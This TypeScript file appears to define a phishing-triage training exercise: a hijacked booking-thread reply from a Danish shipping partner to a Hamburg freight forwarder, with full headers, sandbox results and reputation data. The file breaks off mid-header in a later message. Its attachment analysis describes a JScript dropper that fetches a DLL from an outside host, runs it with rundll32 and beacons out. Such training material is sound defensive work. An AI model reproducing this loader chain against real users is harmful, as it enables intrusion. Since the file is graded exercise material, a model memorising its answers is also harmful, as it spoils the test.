import type { PhishCase } from "../types";

const TEAMS_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36 Edg/159.0.0.0 Teams/25290.205.4069.4894";

export const case_: PhishCase = {
  id: "container-booking-reply",
  title: "Container booking reply",
  channel: "email",
  level: "advanced",
  org: { name: "Elbquai Spedition", sector: "Freight forwarder", country: "Germany", size: "about 480 staff", mailPlatform: "Exchange Online (Germany region)", domain: "elbquai-spedition.de" },
  brief:
    "t.ahlgrimm (Operations) reported a reply in a booking thread with Nordhavn Shipping at 09:41. He says he has not opened the attachment. " +
    "The mail search, the sign-in log and the EDR timelines of the recipients' notebooks (EQ-NB-0418 and EQ-NB-0377) for the morning are attached. " +
    "Work the report: decide what it is, mark what supports your decision, scope it and choose the response.",
  artifact: {
    kind: "email",
    folder: "Reported",
    fromName: "Marta Lindholm",
    fromAddress: "m.lindholm@nordhavn-shipping.dk",
    fromSpot: "s1",
    to: "t.ahlgrimm@elbquai-spedition.de",
    cc: "Jule Ostendorf <j.ostendorf@elbquai-spedition.de>",
    date: "Tue 08/12/2026 09:26",
    dateSpot: "s3",
    subject: "RE: Booking 48817 - customs documents for container NHSU 4471881",
    subjectSpot: "s2",
    clientBanners: [
      { spot: "s4", text: "External sender | This email comes from outside Elbquai Spedition. Be careful with links and attachments." },
    ],
    body: [
      { t: "p", inl: [{ t: "spot", spot: "s5", text: "Dear Torben," }] },
      { t: "p", inl: [{ t: "spot", spot: "s6", text: "Sorry for the late reply. Please find attached the customs release (MRN) and the updated documents for booking 48817, for your records." }] },
      { t: "p", inl: [{ t: "spot", spot: "s7", text: "Med venlig hilsen / Kind regards," }] },
      { t: "small", inl: [{ t: "spot", spot: "s8", text: "Marta Lindholm, Export Coordinator, Nordhavn Shipping A/S, Esbjerg, Denmark" }] },
      { t: "hr" },
      { t: "small", inl: [{ t: "spot", spot: "s9", text: "From: Torben Ahlgrimm <t.ahlgrimm@elbquai-spedition.de>" }] },
      { t: "small", inl: [{ t: "spot", spot: "s10", text: "Sent: Friday, 16 October 2026 14:02" }] },
      { t: "small", inl: ["To: Marta Lindholm <m.lindholm@nordhavn-shipping.dk>"] },
      { t: "small", inl: ["Cc: Jule Ostendorf <j.ostendorf@elbquai-spedition.de>"] },
      { t: "small", inl: ["Subject: RE: Booking 48817 - customs documents for container NHSU 4471881"] },
      { t: "p", inl: [
        "Hi Marta, ",
        { t: "spot", spot: "s11", text: "thanks. We will collect the container at Hamburg CTA on 21 October. Could you send the customs release (MRN) once you have it?" },
        " Best regards, Torben",
      ] },
      { t: "small", inl: [{ t: "spot", spot: "s12", text: "Torben Ahlgrimm | Operations | Elbquai Spedition GmbH | Hamburg" }] },
      { t: "hr" },
      { t: "small", inl: [{ t: "spot", spot: "s13", text: "From: Marta Lindholm <m.lindholm@nordhavn-shipping.dk>" }] },
      { t: "small", inl: ["Sent: Friday, 16 October 2026 11:47"] },
      { t: "small", inl: ["To: Torben Ahlgrimm <t.ahlgrimm@elbquai-spedition.de>"] },
      { t: "small", inl: ["Cc: Jule Ostendorf <j.ostendorf@elbquai-spedition.de>"] },
      { t: "small", inl: ["Subject: Booking 48817 - customs documents for container NHSU 4471881"] },
      { t: "p", inl: [{ t: "spot", spot: "s14", text: "Dear Torben," }] },
      { t: "p", inl: [
        "The booking 48817 for container NHSU 4471881 is confirmed on vessel NORDIC ARROW, ETA Hamburg 20 October. Please find the bill of lading attached. ",
        "I will share the customs documents as soon as we receive them from the broker.",
      ] },
      { t: "small", inl: [{ t: "spot", spot: "s15", text: "Med venlig hilsen / Kind regards, Marta Lindholm, Export Coordinator, Nordhavn Shipping A/S, Esbjerg, Denmark" }] },
    ],
    attachments: [
      {
        spot: "a1",
        name: "Booking_48817_docs.zip",
        size: "39 KB",
        mime: "application/zip",
        sha256: "c88555ff479ce7ef2c75a46a279615fb0fe2e65e7b1d7637408ce293ae95ad77",
        analysis: {
          magic: "Zip archive, 1 entry, not encrypted",
          details: [
            "Entry: Booking_48817_docs.pdf.js (38.6 KB), Windows Script Host JScript, SHA-256 2570e299de2034d5548944205430095eae42b22f9c74612544df9dc7afb323a3",
                        "Script structure: a rotated string array and a 31 KB encoded string passed to eval().",
            "Decoded strings: WScript.Shell, MSXML2.ServerXMLHTTP, http://203.0.113.86/gate/q8.dat, rundll32.exe",
            "Hash lookup (ZIP): unknown to all five engines. Inner script hash first seen 2026-12-08 07:55 UTC; Kestrel: suspicious; Arclight, Vigilo, Northwatch, Bastion: unknown.",
          ],
          sandbox: [
            "explorer.exe > wscript.exe \"C:\\Users\\sandbox\\Downloads\\Booking_48817_docs\\Booking_48817_docs.pdf.js\"",
            "wscript.exe GET http://203.0.113.86/gate/q8.dat (HTTP 200, 412 KB, PE32+ DLL)",
            "File written: C:\\Users\\sandbox\\AppData\\Local\\Temp\\q8.dat, SHA-256 e8345de597640b8406ebb261bf4b9756c0c412f3189d172ef41783305b10b9c6",
            "wscript.exe > rundll32.exe C:\\Users\\sandbox\\AppData\\Local\\Temp\\q8.dat,DllRegisterServer",
            "rundll32.exe TLS connections to 203.0.113.87:2222: 5 in the 5-minute run.",
                      ],
        },
      },
    ],
    headerSpots: [
      { spot: "h11", header: "Authentication-Results", match: "spf=pass (sender IP is 198.51.100.222)" },
      { spot: "h1", header: "From", match: "Marta Lindholm <m.lindholm@nordhavn-shipping.dk>" },
      { spot: "h2", header: "Received", match: "mail.nordhavn-shipping.dk (198.51.100.222)" },
      { spot: "h3", header: "In-Reply-To", match: "FR2P281MB2934" },
      { spot: "h4", header: "Return-Path", match: "m.lindholm@nordhavn-shipping.dk" },
      { spot: "h5", header: "X-Mailer", match: "Microsoft Outlook 16.0" },
      { spot: "h6", header: "DKIM-Signature", match: "d=nordhavn-shipping.dk" },
      { spot: "h7", header: "Received", match: "DESKTOP-JQ4M0TA (unknown [203.0.113.93])" },
      { spot: "h8", header: "Content-Type", match: "===============6647057940298581573==" },
      { spot: "h9", header: "Message-ID", match: "179671836255.6236.8944194919809382952@DESKTOP-JQ4M0TA" },
      { spot: "h10", header: "X-MS-Exchange-AtpMessageProperties", match: "SA|SL" },
    ],
    reportedBy: "t.ahlgrimm@elbquai-spedition.de via the Report button in the mail client, Tue 08/12/2026 09:41",
    rawHeaders: `Received: from FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM (::1) by
 FR3P281MB1708.DEUP281.PROD.OUTLOOK.COM with HTTPS; Tue, 8 Dec 2026 08:26:09
 +0000
Received: from FR4P281CA0233.DEUP281.PROD.OUTLOOK.COM (2603:10a6:d10:e9::13)
 by FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM (2603:10a6:d10:4f::8) with
 Microsoft SMTP Server (version=TLS1_2,
 cipher=TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384) id 15.20.10412.12; Tue, 8 Dec
 2026 08:26:08 +0000
Received: from FR1PEPF00000F7A.DEUP281.PROD.OUTLOOK.COM
 (2603:10a6:d10:e9:cafe::41) by FR4P281CA0233.outlook.office365.com
 (2603:10a6:d10:e9::13) with Microsoft SMTP Server (version=TLS1_3,
 cipher=TLS_AES_256_GCM_SHA384) id 15.20.10412.12 via Frontend Transport; Tue,
 8 Dec 2026 08:26:08 +0000
Received: from mail.nordhavn-shipping.dk (198.51.100.222) by
 FR1PEPF00000F7A.mail.protection.outlook.com (10.167.240.29) with Microsoft
 SMTP Server (version=TLS1_3, cipher=TLS_AES_256_GCM_SHA384) id 15.20.10412.12
 via Frontend Transport; Tue, 8 Dec 2026 08:26:07 +0000
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=nordhavn-shipping.dk;
	s=nh2026; t=1796718364;
	h=From:To:Cc:Subject:Date:Message-ID:In-Reply-To:References:MIME-Version:Content-Type;
	bh=dRZv4kSgCMaUFw52t1EzxjB6vxwQhLJw1ecBMzApRds=;
	b=S8G3oEJQ0v+2HU/rXe5vj23/2NzDkLxQMJBUfkAINUpjtZsfQUO6kx87bu6d
	 coDz0zUs6P8Q9fpM5ScYDoCsPMLAikSHdmOqprcPmXcr2du1MkKug8+bccpYmZGHtrRq2Vvj
	 6qZA0fXjdIw8X6wxt6yOAgVehVkWTSstW3tiTgrzx4eZBnoDeQwcgGvv1ZF1HBNcSGTjxgDa
	 T6n1Zr5M42CaGhJZycazA96wHK45A5LkQBYrAum1HqV14oAfdn96Ek/+Kvwfex4Ct5ixCJbw
	 bh2mB4EMVbDVIcDXh7L8IFGB0csii4IgqAKq3hHF2l/2KD0t+WEGCi1h/G61KygPJw==
Received: from DESKTOP-JQ4M0TA (unknown [203.0.113.93])
	(using TLSv1.3 with cipher TLS_AES_256_GCM_SHA384 (256/256 bits)
	 key-exchange X25519 server-signature RSA-PSS (2048 bits) server-digest SHA256)
	(No client certificate requested)
	(Authenticated sender: m.lindholm@nordhavn-shipping.dk)
	by mail.nordhavn-shipping.dk (Postfix) with ESMTPSA id 4jkBrD19hLz9tLm;
	Tue,  8 Dec 2026 09:26:04 +0100 (CET)
Content-Type: multipart/mixed; boundary="===============6647057940298581573=="
MIME-Version: 1.0
From: Marta Lindholm <m.lindholm@nordhavn-shipping.dk>
To: Torben Ahlgrimm <t.ahlgrimm@elbquai-spedition.de>
Cc: Jule Ostendorf <j.ostendorf@elbquai-spedition.de>
Subject: RE: Booking 48817 - customs documents for container NHSU 4471881
Date: Tue, 08 Dec 2026 09:26:02 +0100
Message-ID: <179671836255.6236.8944194919809382952@DESKTOP-JQ4M0TA>
In-Reply-To:
 <FR2P281MB2934A1C77E1F0D4B7B32E6D9F1182@FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM>
References: <000101dd5d53$532b5380$303c1065$@nordhavn-shipping.dk>
 <FR2P281MB2934A1C77E1F0D4B7B32E6D9F1182@FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM>
X-Mailer: Microsoft Outlook 16.0
Return-Path: <m.lindholm@nordhavn-shipping.dk>
X-MS-Exchange-Organization-ExpirationStartTime: 08 Dec 2026 08:26:08.0411
 (UTC)
X-MS-Exchange-Organization-ExpirationStartTimeReason: OriginalSubmit
X-MS-Exchange-Organization-ExpirationInterval: 1:00:00:00.0000000
X-MS-Exchange-Organization-ExpirationIntervalReason: OriginalSubmit
X-MS-Exchange-Organization-Network-Message-Id:
 3c9a71e2-58f0-4b17-1e44-08df5504e7f9
X-EOPAttributedMessage: 0
X-EOPTenantAttributedMessage: 683ddea5-e6b8-46d7-8a79-0261b69d996a:0
X-MS-Exchange-Organization-MessageDirectionality: Incoming
X-MS-PublicTrafficType: Email
X-MS-TrafficTypeDiagnostic:
 FR1PEPF00000F7A:EE_|FR2P281MB2934:EE_|FR3P281MB1708:EE_
X-MS-Exchange-Organization-AuthSource:
 FR1PEPF00000F7A.DEUP281.PROD.OUTLOOK.COM
X-MS-Exchange-Organization-AuthAs: Anonymous
X-MS-Office365-Filtering-Correlation-Id: 3c9a71e2-58f0-4b17-1e44-08df5504e7f9
X-MS-Exchange-AtpMessageProperties: SA|SL
X-MS-Exchange-Organization-SCL: 1
X-Microsoft-Antispam: BCL:0;ARA:13230040|82310400026|376014|61400799027;
X-Forefront-Antispam-Report:
 CIP:198.51.100.222;CTRY:DK;LANG:en;SCL:1;SRV:;IPV:NLI;SFV:NSPM;H:mail.nordhavn-shipping.dk;PTR:mail.nordhavn-shipping.dk;CAT:NONE;SFS:(13230040)(82310400026)(376014)(61400799027);DIR:INB;
X-MS-Exchange-CrossTenant-OriginalArrivalTime: 08 Dec 2026 08:26:07.8820
 (UTC)
X-MS-Exchange-CrossTenant-Network-Message-Id: 3c9a71e2-58f0-4b17-1e44-08df5504e7f9
X-MS-Exchange-CrossTenant-Id: 683ddea5-e6b8-46d7-8a79-0261b69d996a
X-MS-Exchange-CrossTenant-AuthSource:
 FR1PEPF00000F7A.DEUP281.PROD.OUTLOOK.COM
X-MS-Exchange-CrossTenant-AuthAs: Anonymous
X-MS-Exchange-CrossTenant-FromEntityHeader: Internet
X-MS-Exchange-Transport-CrossTenantHeadersStamped: FR2P281MB2934
X-MS-Exchange-Transport-EndToEndLatency: 00:00:05.0412207
X-MS-Exchange-Processed-By-BccFoldering: 15.20.10412.012
X-Microsoft-Antispam-Mailbox-Delivery:
 ucf:0;jmr:0;auth:0;dest:I;ENG:(910001)(944506478)(944626604)(920097)(930097)(3100021)(140003);`,
    gateway: {
      mxHop: "FR1PEPF00000F7A.mail.protection.outlook.com",
      stamp: `Authentication-Results: spf=pass (sender IP is 198.51.100.222)
 smtp.mailfrom=nordhavn-shipping.dk; dkim=pass (signature was verified)
 header.d=nordhavn-shipping.dk;dmarc=pass action=none
 header.from=nordhavn-shipping.dk;compauth=pass reason=100
Received-SPF: Pass (protection.outlook.com: domain of nordhavn-shipping.dk
 designates 198.51.100.222 as permitted sender) receiver=protection.outlook.com;
 client-ip=198.51.100.222; helo=mail.nordhavn-shipping.dk; pr=C`,
    },
  },
  tools: {
    people: [
      { user: "t.ahlgrimm", role: "Operations, export bookings (reported the reply)" },
      { user: "j.ostendorf", role: "Export documentation clerk" },
      { user: "m.lindholm", role: "Booking coordinator at Nordhavn Shipping (partner company, outside our directory)" },
    ],
    urls: [
      {
        url: "http://203.0.113.86/gate/q8.dat",
        finalUrl: "http://203.0.113.86/gate/q8.dat",
        finalTitle: "(binary download, 412 KB)",
        httpRequests: [
          { method: "GET", url: "http://203.0.113.86/gate/q8.dat", status: 404, note: "Sandbox browser user agent (Chrome on Windows): text/html, 162 bytes, nginx error page" },
          { method: "GET", url: "http://203.0.113.86/gate/q8.dat", status: 200, note: "Replayed with the script's user agent (Mozilla/4.0 (compatible; Win32; WinHttp.WinHttpRequest.5)): application/octet-stream, 412 KB, MZ header, PE32+ DLL, SHA-256 e8345de597640b8406ebb261bf4b9756c0c412f3189d172ef41783305b10b9c6" },
        ],
        screenshotNote: "Screenshot: blank (the response is not HTML). Request 1, browser user agent: HTTP 404, nginx error page, 162 bytes. Request 2, the script's user agent: HTTP 200, 412 KB, PE32+ DLL.",
      },
    ],
    domains: [
      {
        domain: "nordhavn-shipping.dk",
        registered: "2006-01-17",
        registrar: "One.com A/S",
        registrant: "Nordhavn Shipping A/S",
        nameServers: ["ns01.one.com", "ns02.one.com"],
        mx: ["10 mail.nordhavn-shipping.dk"],
        spf: "v=spf1 mx ip4:198.51.100.222 -all",
        dmarc: "v=DMARC1; p=quarantine; rua=mailto:dmarc@nordhavn-shipping.dk",
        dkim: [{ selector: "nh2026", record: "v=DKIM1; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAr9BjsfSu0GtP3+6R/niQPyRBA15yX9JKTOrgQIKfIOp9rGzpgfR04G45/usQfEIYz5itBF67A+8lZYRi+jy+hO6GQjf3IEUpjUJMW/KSc6rDNQ5TfzmI/+JKuO3v1l2IK9YSqQbCho80fN0RGxo2d50LDEhdQTzOUcQZ5eT3eNiKoYToaDTPsAHULQI0rx5lDF2ZZ/a1b5pV+bak5H0Hjc6TRs7aYAyQeyzSdtWLq7BllnWHADUpTuhm7+6ljPumNlwL4ZPyjA1qeHfYqGWTHpBLN3fPP3hOwqqMuhTfU7628qJSiKBIT9+JNuBgs4yn3yQdZwRZXig2DL7znz88XwIDAQAB" }],
        a: ["198.51.100.45"],
        asn: "AS64526 (Nordic Web Hosting ApS, DK)",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "clean" },
          { engine: "Northwatch", verdict: "clean" },
          { engine: "Kestrel", verdict: "clean" },
          { engine: "Bastion", verdict: "clean" },
        ],
        categories: ["Shipping and logistics"],
        firstSeen: "2006-02-03",
      },
    ],
    ips: [
      {
        ip: "198.51.100.222",
        asn: "AS64668 (Vesterhav Fiber A/S)",
        country: "Denmark",
        rdns: "mail.nordhavn-shipping.dk",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "clean" },
          { engine: "Northwatch", verdict: "clean", note: "Outbound mail volume on 2026-12-08 above its 30-day average" },
          { engine: "Kestrel", verdict: "clean" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
      {
        ip: "198.51.100.221",
        asn: "AS64668 (Vesterhav Fiber A/S)",
        country: "Denmark",
        rdns: "gw.nordhavn-shipping.dk",
        reputation: [
          { engine: "Arclight", verdict: "clean" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "clean" },
          { engine: "Kestrel", verdict: "unrated" },
          { engine: "Bastion", verdict: "clean" },
        ],
      },
      {
        ip: "203.0.113.93",
        asn: "AS64523 (Lintas Residential Broadband)",
        country: "Indonesia",
        reputation: [
          { engine: "Arclight", verdict: "suspicious", note: "ASN type: ISP (consumer broadband)" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "unrated" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
      {
        ip: "203.0.113.86",
        asn: "AS64522 (Coldharbor Servers EOOD)",
        country: "Bulgaria",
        reputation: [
          { engine: "Arclight", verdict: "suspicious", note: "HTTP 200 application/octet-stream (PE32+ DLL) on /gate/*.dat for a WinHttp user agent, HTTP 404 for a browser; first seen 2026-12-07" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "unrated" },
          { engine: "Kestrel", verdict: "suspicious" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
      {
        ip: "203.0.113.87",
        asn: "AS64522 (Coldharbor Servers EOOD)",
        country: "Bulgaria",
        reputation: [
          { engine: "Arclight", verdict: "suspicious", note: "TLS on port 2222, self-signed certificate; first seen 2026-12-07" },
          { engine: "Vigilo", verdict: "unrated" },
          { engine: "Northwatch", verdict: "suspicious" },
          { engine: "Kestrel", verdict: "suspicious" },
          { engine: "Bastion", verdict: "unrated" },
        ],
      },
    ],
    messageTrace: { recipients: 2, delivered: 2 },
    mailboxSearch: {
      tz: "CET/CEST (Europe/Berlin)",
      rows: [
        { spot: "e1", time: "2026-12-08 09:26:07", recipient: "t.ahlgrimm@elbquai-spedition.de", sender: "m.lindholm@nordhavn-shipping.dk", subject: "RE: Booking 48817 - customs documents for container NHSU 4471881", status: "Delivered (Inbox); reported 09:41", messageId: "<179671836255.6236.8944194919809382952@DESKTOP-JQ4M0TA>" },
        { spot: "e13", time: "2026-12-08 09:26:07", recipient: "j.ostendorf@elbquai-spedition.de", sender: "m.lindholm@nordhavn-shipping.dk", subject: "RE: Booking 48817 - customs documents for container NHSU 4471881", status: "Delivered (Inbox)", messageId: "<179671836255.6236.8944194919809382952@DESKTOP-JQ4M0TA>" },
        { spot: "e2", time: "2026-11-19 10:05:36", recipient: "t.ahlgrimm@elbquai-spedition.de", sender: "m.lindholm@nordhavn-shipping.dk", subject: "Booking 49203 - arrival notice for container NHSU 4502914", status: "Delivered (Inbox)", messageId: "<000201dd7805$20b6bf80$93a39367$@nordhavn-shipping.dk>", open: "m2" },
        { spot: "e3", time: "2026-10-16 14:02:37", recipient: "m.lindholm@nordhavn-shipping.dk", sender: "t.ahlgrimm@elbquai-spedition.de", subject: "RE: Booking 48817 - customs documents for container NHSU 4471881", status: "Sent", messageId: "<FR2P281MB2934A1C77E1F0D4B7B32E6D9F1182@FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM>" },
        { spot: "e4", time: "2026-10-16 11:47:20", recipient: "t.ahlgrimm@elbquai-spedition.de", sender: "m.lindholm@nordhavn-shipping.dk", subject: "Booking 48817 - customs documents for container NHSU 4471881", status: "Delivered (Inbox)", messageId: "<000101dd5d53$532b5380$303c1065$@nordhavn-shipping.dk>", open: "m1" },
        { spot: "e14", time: "2026-10-16 11:47:20", recipient: "j.ostendorf@elbquai-spedition.de", sender: "m.lindholm@nordhavn-shipping.dk", subject: "Booking 48817 - customs documents for container NHSU 4471881", status: "Delivered (Inbox)", messageId: "<000101dd5d53$532b5380$303c1065$@nordhavn-shipping.dk>", open: "m1" },
      ],
      messages: [
        {
          id: "m1",
          from: "Marta Lindholm <m.lindholm@nordhavn-shipping.dk>",
          to: "Torben Ahlgrimm <t.ahlgrimm@elbquai-spedition.de>; Cc: Jule Ostendorf <j.ostendorf@elbquai-spedition.de>",
          date: "Fri, 16 Oct 2026 11:47:15 +0200",
          subject: "Booking 48817 - customs documents for container NHSU 4471881",
          rawHeaders: `Received: from FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM (::1) by
 FR3P281MB1708.DEUP281.PROD.OUTLOOK.COM with HTTPS; Fri, 16 Oct 2026 09:47:20
 +0000
Received: from FR4P281CA0117.DEUP281.PROD.OUTLOOK.COM (2603:10a6:d10:e9::7) by
 FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM (2603:10a6:d10:4f::8) with Microsoft
 SMTP Server (version=TLS1_2, cipher=TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384) id
 15.20.10412.12; Fri, 16 Oct 2026 09:47:19 +0000
Received: from FR1PEPF00000F7A.DEUP281.PROD.OUTLOOK.COM
 (2603:10a6:d10:e9:cafe::41) by FR4P281CA0117.outlook.office365.com
 (2603:10a6:d10:e9::7) with Microsoft SMTP Server (version=TLS1_3,
 cipher=TLS_AES_256_GCM_SHA384) id 15.20.10412.12 via Frontend Transport; Fri,
 16 Oct 2026 09:47:19 +0000
Authentication-Results: spf=pass (sender IP is 198.51.100.222)
 smtp.mailfrom=nordhavn-shipping.dk; dkim=pass (signature was verified)
 header.d=nordhavn-shipping.dk;dmarc=pass action=none
 header.from=nordhavn-shipping.dk;compauth=pass reason=100
Received-SPF: Pass (protection.outlook.com: domain of nordhavn-shipping.dk
 designates 198.51.100.222 as permitted sender) receiver=protection.outlook.com;
 client-ip=198.51.100.222; helo=mail.nordhavn-shipping.dk; pr=C
Received: from mail.nordhavn-shipping.dk (198.51.100.222) by
 FR1PEPF00000F7A.mail.protection.outlook.com (10.167.240.29) with Microsoft
 SMTP Server (version=TLS1_3, cipher=TLS_AES_256_GCM_SHA384) id 15.20.10412.12
 via Frontend Transport; Fri, 16 Oct 2026 09:47:18 +0000
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=nordhavn-shipping.dk;
	s=nh2026; t=1792144037;
	h=From:To:Cc:Subject:Date:Message-ID:MIME-Version:Content-Type;
	bh=ZiaWSxK3qCqizjaumtV7i/cQdX1USNy0nubsuzZ5490=;
	b=OdCXY/PdNktcmo+hB0wr6Ngz5jsh+dZU0mb0TAIYDMvI+Y+T/MGBso1gMDdy
	 qFBoaS/kVo2Edps7/H4ipRXI9+Gq6CoHGQOTqto9NKNPuo/cHPgKvb/Y9cT7y4qgdx6HrHdU
	 f3XkgVJNkfIA4h0q4DpV9Rt2KQIQBteRDgqEOXOQ0p4tP22DZdLDxfhMtBWD+T0JGs82NUlk
	 Wqo5X9EMRIUIKJLw/R0EXhX1kms3cvgJx/KDH4IWKXdGYLEjF8ojJwYOa0Qc79p1/4hTrBNN
	 J5m1Vz7b+n5QoKJnMhEgm7NSmtgjXbWN6EMmtLEvG01nxe6WvPVvCI2vcw6ILE9G3g==
Received: from NHPC-014 (gw.nordhavn-shipping.dk [198.51.100.221])
	(using TLSv1.2 with cipher ECDHE-RSA-AES256-GCM-SHA384 (256/256 bits))
	(No client certificate requested)
	(Authenticated sender: m.lindholm@nordhavn-shipping.dk)
	by mail.nordhavn-shipping.dk (Postfix) with ESMTPSA id 4j5g8P61Dlz9sWp;
	Fri, 16 Oct 2026 11:47:17 +0200 (CEST)
From: "Marta Lindholm" <m.lindholm@nordhavn-shipping.dk>
To: "Torben Ahlgrimm" <t.ahlgrimm@elbquai-spedition.de>
Cc: "Jule Ostendorf" <j.ostendorf@elbquai-spedition.de>
Subject: Booking 48817 - customs documents for container NHSU 4471881
Date: Fri, 16 Oct 2026 11:47:15 +0200
Message-ID: <000101dd5d53$532b5380$303c1065$@nordhavn-shipping.dk>
MIME-Version: 1.0
Content-Type: multipart/mixed;
	boundary="----=_NextPart_000_0001_01DD5D53.532B5380"
X-Mailer: Microsoft Outlook 16.0
Thread-Index: Ad1dU1MrnTlsiW4tV54TW0GoC+0AWg==
Content-Language: da
Return-Path: <m.lindholm@nordhavn-shipping.dk>
X-MS-Exchange-Organization-AuthAs: Anonymous
X-MS-Exchange-AtpMessageProperties: SA|SL
X-Microsoft-Antispam: BCL:0;ARA:13230040|82310400026|376014;
X-Forefront-Antispam-Report:
 CIP:198.51.100.222;CTRY:DK;LANG:en;SCL:1;SRV:;IPV:NLI;SFV:NSPM;H:mail.nordhavn-shipping.dk;PTR:mail.nordhavn-shipping.dk;CAT:NONE;SFS:(13230040)(82310400026)(376014);DIR:INB;
X-MS-Exchange-CrossTenant-Id: 683ddea5-e6b8-46d7-8a79-0261b69d996a`,
          body:
            "Dear Torben,\n\nThe booking 48817 for container NHSU 4471881 is confirmed on vessel NORDIC ARROW, ETA Hamburg 20 October. Please find the bill of lading attached. " +
            "I will share the customs documents as soon as we receive them from the broker.\n\nMed venlig hilsen / Kind regards,\nMarta Lindholm, Export Coordinator, Nordhavn Shipping A/S, Esbjerg, Denmark\n\nAttachment: BL_NHSU4471881.pdf (212 KB)",
        },
        {
          id: "m2",
          from: "Marta Lindholm <m.lindholm@nordhavn-shipping.dk>",
          to: "Torben Ahlgrimm <t.ahlgrimm@elbquai-spedition.de>",
          date: "Thu, 19 Nov 2026 10:05:31 +0100",
          subject: "Booking 49203 - arrival notice for container NHSU 4502914",
          rawHeaders: `Received: from FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM (::1) by
 FR3P281MB1708.DEUP281.PROD.OUTLOOK.COM with HTTPS; Thu, 19 Nov 2026 09:05:36
 +0000
Received: from FR4P281CA0390.DEUP281.PROD.OUTLOOK.COM (2603:10a6:d10:e9::2c)
 by FR2P281MB2934.DEUP281.PROD.OUTLOOK.COM (2603:10a6:d10:4f::8) with
 Microsoft SMTP Server (version=TLS1_2,
 cipher=TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384) id 15.20.10412.12; Thu, 19 Nov
 2026 09:05:35 +0000
Received: from FR1PEPF00000F7A.DEUP281.PROD.OUTLOOK.COM
 (2603:10a6:d10:e9:cafe::41) by FR4P281CA0390.outlook.office365.com
 (2603:10a6:d10:e9::2c) with Microsoft SMTP Server (version=TLS1_3,
 cipher=TLS_AES_256_GCM_SHA384) id 15.20.10412.12 via Frontend Transport; Thu,
 19 Nov 2026 09:05:35 +0000
Authentication-Results: spf=pass (sender IP is 198.51.100.222)
 smtp.mailfrom=nordhavn-shipping.dk; dkim=pass (signature was verified)
 header.d=nordhavn-shipping.dk;dmarc=pass action=none
 header.from=nordhavn-shipping.dk;compauth=pass reason=100
Received-SPF: Pass (protection.outlook.com: domain of nordhavn-shipping.dk
 designates 198.51.100.222 as permitted sender) receiver=protection.outlook.com;
 client-ip=198.51.100.222; helo=mail.nordhavn-shipping.dk; pr=C
Received: from mail.nordhavn-shipping.dk (198.51.100.222) by
 FR1PEPF00000F7A.mail.protection.outlook.com (10.167.240.29) with Microsoft
 SMTP Server (version=TLS1_3, cipher=TLS_AES_256_GCM_SHA384) id 15.20.10412.12
 via Frontend Transport; Thu, 19 Nov 2026 09:05:34 +0000
DKIM-Signature: v=1; a=rsa-sha256; c=relaxed/relaxed; d=nordhavn-shipping.dk;
	s=nh2026; t=1795079133;
	h=From:To:Subject:Date:Message-ID:MIME-Version:Content-Type;
	bh=y8ORFzmHhXgq+XVO4NQvDbUzg7CxWU4CpZhOkoiar+0=;
	b=ShDb6XPiScDmD3kvriCnJ6zATvjgEEHaSqyJOyukri4MXdpJypO7GujTYTTx
	 ZUQJC1uaI9R1sEc1uTuErmJPsD14oGsbr+QIZ6YS4Y3Oy5O7LPFUtAML94HwIhlgFUl7yWd2
	 V9a7UGYuppgC6nJHAeNmfpRMOlX54NuaLi3nDS26zyqwiJf6KsquCRgmTDa4sECu9LiB1yBU
	 Ket/Pb5eYONpE9hI7jvTjP9yrBQl7MXmlVsCXeAmYIitDCwpJ7xD1KaVfQIuHZeM0SVcFJIc
	 Na4AGonjLp8JyUAqoGAUfiu9vMaUdReF63S9cidnaN7MTloyCakBFnNo12WGbGqvKw==
Received: from NHPC-014 (gw.nordhavn-shipping.dk [198.51.100.221])
	(using TLSv1.2 with cipher ECDHE-RSA-AES256-GCM-SHA384 (256/256 bits))
	(No client certificate requested)
	(Authenticated sender: m.lindholm@nordhavn-shipping.dk)
	by mail.nordhavn-shipping.dk (Postfix) with ESMTPSA id 4jVXcY4C8Vz9sVc
	for <t.ahlgrimm@elbquai-spedition.de>; Thu, 19 Nov 2026 10:05:33 +0100 (CET)
From: "Marta Lindholm" <m.lindholm@nordhavn-shipping.dk>
To: "Torben Ahlgrimm" <t.ahlgrimm@elbquai-spedition.de>
Subject: Booking 49203 - arrival notice for container NHSU 4502914
Date: Thu, 19 Nov 2026 10:05:31 +0100
Message-ID: <000201dd7805$20b6bf80$93a39367$@nordhavn-shipping.dk>
MIME-Version: 1.0
Content-Type: multipart/mixed;
	boundary="----=_NextPart_000_0002_01DD7805.20B6BF80"
X-Mailer: Microsoft Outlook 16.0
Thread-Index: Ad14BSC22kvCRWvctJddjshWoJ0BDQ==
Content-Language: da
Return-Path: <m.lindholm@nordhavn-shipping.dk>
X-MS-Exchange-Organization-AuthAs: Anonymous
X-MS-Exchange-AtpMessageProperties: SA|SL
X-Microsoft-Antispam: BCL:0;ARA:13230040|82310400026|376014;
X-Forefront-Antispam-Report:
